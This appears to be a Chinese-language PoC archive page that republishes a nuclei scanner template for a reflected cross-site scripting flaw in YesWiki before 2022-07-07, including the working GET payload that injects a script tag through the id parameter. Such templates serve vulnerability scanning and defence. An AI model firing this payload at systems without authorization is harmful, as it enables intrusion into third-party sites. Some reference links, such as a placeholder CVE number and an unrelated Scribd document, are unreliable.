---
title: 'yeswiki-xss: YesWiki <2022-07-07 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: yeswiki
product: YesWiki
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-xss.yaml
biupoc_url: https://poc.biu.life/ti/z_CvwpODviccfTNsrpjJO8xPfKIH6fwOdpXV4SCJd276dJaz6fxvbsJAmgcECQqvg91eir23ofq-uoa_ngF2p_uzcITkaNXD7JjcCA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-?????.yaml
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/yeswiki/yeswiki-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits/main/http/cves/2022
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2025/CVE-2025-46549.yaml
---

# yeswiki-xss: YesWiki <2022-07-07 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/z_CvwpODviccfTNsrpjJO8xPfKIH6fwOdpXV4SCJd276dJaz6fxvbsJAmgcECQqvg91eir23ofq-uoa_ngF2p_uzcITkaNXD7JjcCA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：YesWiki
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

YesWiki before 2022-07-07 contains a cross-site scripting vulnerability via the id parameter in the AccueiL URL.

## PoC

```yaml
id: yeswiki-xss

info:
  name: YesWiki <2022-07-07 - Cross-Site Scripting
  author: arafatansari
  severity: medium
  description: |
    YesWiki before 2022-07-07 contains a cross-site scripting vulnerability via the id parameter in the AccueiL URL.
  reference:
    - https://huntr.dev/bounties/de4db96c-2717-4c0e-b7aa-eee756ca19d3/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N
    cvss-score: 6.5
    cwe-id: CWE-79
    cpe: cpe:2.3:a:yeswiki:yeswiki:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"yeswiki"
    product: yeswiki
    vendor: yeswiki
  tags: yeswiki,huntr,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/?PagePrincipale/rss&id=1%27%3Cscript%3Ealert(document.domain)%3C/script%3E'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(document.domain)</script>"
          - "Query failed:"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100cfd2fea4bc140724e38daaf0cfd85bccf62debbcaa2b9d30477ecde14cb9e54902206d5a4258597e65a32daa79347ddfac65ca347fd4ac32569322b79740b05235fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yeswiki-xss-yeswiki-2022-07-07-cross-site-scripting.yaml`](../../pocs/2025/2025_yeswiki-xss-yeswiki-2022-07-07-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-?????.yaml
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/yeswiki/yeswiki-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits/main/http/cves/2022
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2025/CVE-2025-46549.yaml
